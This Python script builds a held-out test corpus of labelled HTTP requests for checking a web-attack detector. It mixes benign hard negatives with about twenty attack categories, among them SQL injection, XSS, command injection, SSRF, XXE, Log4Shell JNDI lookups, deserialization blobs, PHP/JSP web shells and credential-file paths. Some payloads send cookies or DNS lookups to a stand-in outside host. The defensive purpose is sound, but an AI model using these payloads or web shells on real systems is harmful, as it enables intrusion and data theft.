#!/usr/bin/env python3
"""Second independent corpus for the overfitting check.

The payload strings here differ from both training corpora and from
`unseen_corpus.py`, so this set can be used to confirm that the detector
generalises instead of memorising the previous evaluation.

Usage:
  python3 scripts/unseen2_corpus.py --out /tmp/corpus_unseen2.json
"""

from __future__ import annotations

import argparse
import json
import urllib.parse
from pathlib import Path

from unseen_corpus import b64, item, pct

PER = 40


def build() -> list[dict]:
    rows: list[dict] = []

    cases: list[tuple[str, str, str, list[str], str, str]] = [
        (
            "set2_sqli",
            "POST",
            "/api/report/run",
            [
                "' OR 2 BETWEEN 1 AND 3--",
                "'||'a'='a",
                "1' AND JSON_EXTRACT('{\"a\":1}','$.a')=1--",
                "1' AND SUBSTR('abc',1,1)='a",
                "'; MERGE INTO audit VALUES (1)--",
                "1' OR '1' LIKE '1",
                "1' AND 1=1 ORDER BY 12--",
                "1' XOR 1=0--",
                "1' OR 1<=>1--",
                "1' AND GREATEST(1,2)=2--",
            ],
            "json",
            "filter",
        ),
        (
            "set2_xss",
            "POST",
            "/api/feedback/submit",
            [
                "\"><svg/onload=confirm(1)>",
                "<img src=x onerror=top['al'+'ert'](1)>",
                "<body/onload=alert(1)>",
                "<a href=java&#x73;cript:alert(1)>x</a>",
                "<div style=\"background:url(javascript:alert(1))\">x</div>",
                "<svg><foreignObject><iframe srcdoc='<script>alert(1)</script>'></foreignObject></svg>",
                "<marquee onfinish=alert(1)>",
                "<video><source onerror=alert(1)></video>",
                "<object data=\"data:text/html,<script>alert(1)</script>\">",
                "<img src=x onerror=self['fetch']('//198.51.100.7/'+document.cookie)>",
            ],
            "json",
            "comment",
        ),
        (
            "set2_traversal",
            "GET",
            "/api/static/open",
            [
                "..%2f..%2f..%2fetc%2fissue",
                "%2e%2e%5c%2e%2e%5cetc%5chostname",
                "....\\....\\....\\windows\\win.ini",
                "/etc/./passwd",
                "..%00/etc/passwd",
                ".%2e/.%2e/etc/hostname",
                "..%2f..%2fproc%2fself%2fcmdline",
                "/var/www/html/../config/.env.production",
                "..;/..;/..;/etc/group",
                "file:%2f%2f%2fetc%2fos-release",
            ],
            "query",
            "p",
        ),
        (
            "set2_cmdi",
            "POST",
            "/api/tools/traceroute",
            [
                "example.org;nslookup x.198.51.100.7",
                "example.org|timeout 3 id",
                "example.org${@:0}",
                "example.org$((1+1))",
                "example.org;printf${IFS}%s${IFS}id",
                "example.org%0d%0aid",
                "example.org;awk 'BEGIN{system(\"id\")}'",
                "example.org;cp /etc/hostname /tmp/x",
                "example.org`uname${IFS}-a`",
                "example.org;sh -c 'id'",
            ],
            "json",
            "host",
        ),
        (
            "set2_ssrf",
            "POST",
            "/api/fetch/preview",
            [
                "http://[0:0:0:0:0:ffff:127.0.0.1]/",
                "http://127.0.0.01/",
                "http://198.51.100.7@127.0.0.1/",
                "http://metadata/computeMetadata/v1/",
                "http://127.0.0.1:2375/version",
                "http://10.1.2.3:8080/health",
                "http://172.20.0.1/",
                "http://192.168.100.1/",
                "http://[::1]:6379/",
                "http://0x7f.0.0.1/",
            ],
            "json",
            "url",
        ),
        (
            "set2_xxe",
            "POST",
            "/api/soap/legacy",
            [
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/machine-id\">]><r>&x;</r>",
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/group\">]><r a=\"&x;\"/>",
                "<r xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include href=\"file:///etc/mtab\"/></r>",
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % f SYSTEM \"file:///etc/passwd\">%f;]><r/>",
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"http://198.51.100.7/d.dtd\">]><r>&x;</r>",
            ],
            "xml",
            "",
        ),
        (
            "set2_ssti",
            "POST",
            "/api/email/render",
            [
                "{{dict(a=1)}}",
                "{{lipsum['__globals__']}}",
                "{%print(1)%}",
                "${''.getClass()}",
                "<%=request.getParameter('x')%>",
                "${{3*3}}",
                "{{config.__class__.__init__.__globals__}}",
                "{{self._TemplateReference__context}}",
                "{{().__class__.__bases__[0].__subclasses__()}}",
                "{% include 'etc/passwd' %}",
            ],
            "json",
            "body",
        ),
        (
            "set2_ldap",
            "POST",
            "/api/staff/login",
            [
                "*)(sn=*))(|(sn=*",
                "\\28cn=\\2a\\29",
                "jane)(|(mail=*))",
                "*)(&(objectCategory=person)",
                "x)(|(displayName=x*))",
            ],
            "json",
            "user",
        ),
        (
            "set2_nosql",
            "POST",
            "/api/member/session",
            [
                '{"$bitsAllSet": 1}',
                '{"$size": 1}',
                '{"$comment": "x"}',
                '{"$expr": {"$gt": ["$balance", 0]}}',
                '{"$jsonSchema": {"required": ["pin"]}}',
            ],
            "json",
            "pin",
        ),
        (
            "set2_log4shell",
            "GET",
            "/api/catalog/list",
            [
                "${jndi:ldap://198.51.100.7:1389/x}",
                "${${lower:j}ndi:ldap://198.51.100.7/x}",
                "${jndi:rmi://198.51.100.7/x}",
                "${jndi:ldap://127.0.0.1:10389/x}",
            ],
            "header",
            "X-Client-Trace",
        ),
        (
            "set2_crlf",
            "GET",
            "/api/locale/switch",
            [
                "%0d%0aX-Test:%201",
                "%250d%250aSet-Cookie:%20a=1",
                "%0aContent-Type:%20text/html",
                "%E5%98%8A%E5%98%8DX-Test:%201",
            ],
            "query",
            "lang",
        ),
        (
            "set2_redirect",
            "GET",
            "/api/sso/continue",
            [
                "https:////198.51.100.7",
                "///198.51.100.7",
                "//198.51.100.7/%2e%2e",
                "https://app.example.com\\@198.51.100.7",
                "//198.51.100.7:443/",
            ],
            "query",
            "continue",
        ),
        (
            "set2_deserialization",
            "POST",
            "/api/cache/load",
            [
                "rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQAAAAAAAAABAwAAeHB4",
                'O:3:"Foo":1:{s:3:"cmd";s:2:"id";}',
                "gASVHwAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==",
                "!!python/object/apply:subprocess.check_output [['id']]",
                '{"@type":"java.lang.AutoCloseable","val":"calc"}',
            ],
            "json",
            "blob",
        ),
        (
            "set2_webshell",
            "POST",
            "/api/files/attach",
            [
                "<?php $c=$_COOKIE['x']; system($c); ?>",
                "<?= `uname -a` ?>",
                "<?php array_map('system', $_GET); ?>",
                "<%@ page import=\"java.lang.Runtime\" %><% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>",
                "<?php $f=base64_decode($_POST['p']); eval($f); ?>",
            ],
            "multipart",
            "",
        ),
        (
            "set2_prototype",
            "POST",
            "/api/widgets/save",
            [
                '{"__proto__":{"hidden":true},"constructor":{"prototype":{"x":1}}}',
                '{"a":{"__proto__.y":1}}',
                '{"constructor[prototype][admin]":true}',
                '{"__proto__":null}',
            ],
            "json",
            "options",
        ),
        (
            "set2_graphql",
            "POST",
            "/api/gql/v2",
            [
                'query{user(id:"\' OR 1=1--"){id}}',
                'query{search(q:"<svg onload=alert(1)>"){id}}',
                'query{node(id:"/etc/passwd"){id}}',
                'query{__schema{queryType{name}}}',
                'mutation{setRole(role:"admin"){ok}}',
            ],
            "graphql",
            "",
        ),
        (
            "set2_jwt",
            "GET",
            "/api/console/me",
            [
                "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI5OTkiLCJyb2xlIjoiYWRtaW4ifQ.c2ln",
                "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiI5OTkiLCJpc0FkbWluIjp0cnVlfQ.",
                "eyJhbGciOiJIUzI1NiIsImtpZCI6Ii4uLy4uL2V0Yy9wYXNzd2QifQ.eyJzdWIiOiI5OTkifQ.c2ln",
            ],
            "auth",
            "",
        ),
        (
            "set2_hpp_host",
            "GET",
            "/api/account/link",
            [
                "role=user&role=admin&next=/console",
                "email=a%40example.com&email=b%40example.com",
                "id=1&id=2&id=3",
            ],
            "query",
            "",
        ),
        (
            "set2_sensitive",
            "GET",
            "/assets/config.json",
            [
                "/.env.backup",
                "/id_rsa",
                "/db.sqlite",
                "/web.config",
                "/appsettings.Production.json",
                "/.npmrc",
                "/.docker/config.json",
                "/phpmyadmin/",
                "/.well-known/../.env",
                "/storage/logs/laravel.log",
            ],
            "path",
            "",
        ),
    ]

    for category, method, path, payloads, shape, field in cases:
        for index in range(PER):
            payload = payloads[index % len(payloads)]
            if category == "set2_log4shell":
                rows.append(item(index, category, method, f"{path}?page={index % 3}",
                                 extra_headers={field: f"trace-{index} {payload}"}))
                continue
            if category == "set2_jwt":
                rows.append(item(index, category, method, path,
                                 extra_headers={"Authorization": f"Bearer {payload}"}))
                continue
            if category == "set2_hpp_host":
                if payload.startswith("role="):
                    rows.append(item(index, category, method, path, query=payload))
                else:
                    rows.append(item(index, category, method, "/api/account/invite",
                                     query=payload, extra_headers={"X-Forwarded-Host": "198.51.100.7"}))
                continue
            if category == "set2_sensitive":
                rows.append(item(index, category, method, f"/assets/config.json{payload}" if payload.startswith("/.") else payload))
                continue
            if shape == "query":
                rows.append(item(index, category, method, path,
                                 query=urllib.parse.urlencode({field: payload})))
            elif shape == "path":
                rows.append(item(index, category, method, path))
            elif shape == "xml":
                rows.append(item(index, category, method, path, body=payload, ctype="application/xml"))
            elif shape == "graphql":
                rows.append(item(index, category, method, path,
                                 body=json.dumps({"query": payload}), ctype="application/json"))
            elif shape == "multipart":
                boundary = f"----Set2{index:014x}"
                body = (
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="doc"; filename="doc{index}.png"\r\n'
                    "Content-Type: image/png\r\n\r\n"
                    + payload + "\r\n"
                    f"--{boundary}--\r\n"
                )
                rows.append(item(index, category, method, path, body=body,
                                 ctype=f"multipart/form-data; boundary={boundary}"))
            else:
                if index % 3 == 0 and shape == "json":
                    body = json.dumps({field: b64(payload)}, ensure_ascii=False)
                elif index % 3 == 1 and shape == "json":
                    body = json.dumps({field: pct(payload)}, ensure_ascii=False)
                else:
                    body = json.dumps({field: payload, "page": 1}, ensure_ascii=False)
                rows.append(item(index, category, method, path, body=body, ctype="application/json"))

    # Benign hard negatives with the new endpoints.
    benign = [
        "union station parking",
        "select option disabled",
        "drop shadow css",
        "error 502 troubleshooting",
        "redirect 308 permanent",
        "javascript event listener",
        "sqlite file header",
        "base64 encode image",
        "graphql pagination cursor",
        "jwt expiry best practice",
    ]
    for index in range(400):
        kind = index % 5
        if kind == 0:
            rows.append({
                "id": f"set2-normal-{index:03d}", "source": "unseen2", "category": "set2_benign_search",
                "label": "normal", "split": "heldout", "method": "GET", "path": "/api/catalog/search",
                "query": urllib.parse.urlencode({"q": benign[index % len(benign)], "page": index % 5 + 1}),
                "headers": {"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
                "body": None, "content_type": None,
            })
        elif kind == 1:
            rows.append({
                "id": f"set2-normal-{index:03d}", "source": "unseen2", "category": "set2_benign_json",
                "label": "normal", "split": "heldout", "method": "POST", "path": "/api/report/run",
                "query": None,
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"},
                "body": json.dumps({"filter": "created_at >= '2026-01-01'", "limit": 20, "sort": "created_at desc"}),
                "content_type": "application/json",
            })
        elif kind == 2:
            rows.append({
                "id": f"set2-normal-{index:03d}", "source": "unseen2", "category": "set2_benign_upload",
                "label": "normal", "split": "heldout", "method": "POST", "path": "/api/files/attach",
                "query": None,
                "headers": {"User-Agent": "Mozilla/5.0"},
                "body": "{\"name\":\"report.pdf\",\"size\":2048,\"checksum\":\"a1b2c3\"}",
                "content_type": "application/json",
            })
        elif kind == 3:
            rows.append({
                "id": f"set2-normal-{index:03d}", "source": "unseen2", "category": "set2_benign_auth",
                "label": "normal", "split": "heldout", "method": "GET", "path": "/api/console/me",
                "query": None,
                "headers": {"User-Agent": "Mozilla/5.0", "Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIiwiZXhwIjo5OTk5OTk5OTk5fQ." + "x" * 43},
                "body": None, "content_type": None,
            })
        else:
            rows.append({
                "id": f"set2-normal-{index:03d}", "source": "unseen2", "category": "set2_benign_redirect",
                "label": "normal", "split": "heldout", "method": "GET", "path": "/api/sso/continue",
                "query": urllib.parse.urlencode({"continue": "/console/settings", "state": f"st{index}"}),
                "headers": {"User-Agent": "Mozilla/5.0"}, "body": None, "content_type": None,
            })

    return rows


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", required=True)
    args = parser.parse_args()
    rows = build()
    Path(args.out).write_text(json.dumps(rows, ensure_ascii=False, indent=1), encoding="utf-8")
    categories = sorted({row["category"] for row in rows if row["label"] == "attack"})
    print(f"wrote {args.out}: {len(rows)} requests, {len(categories)} attack categories")


if __name__ == "__main__":
    main()
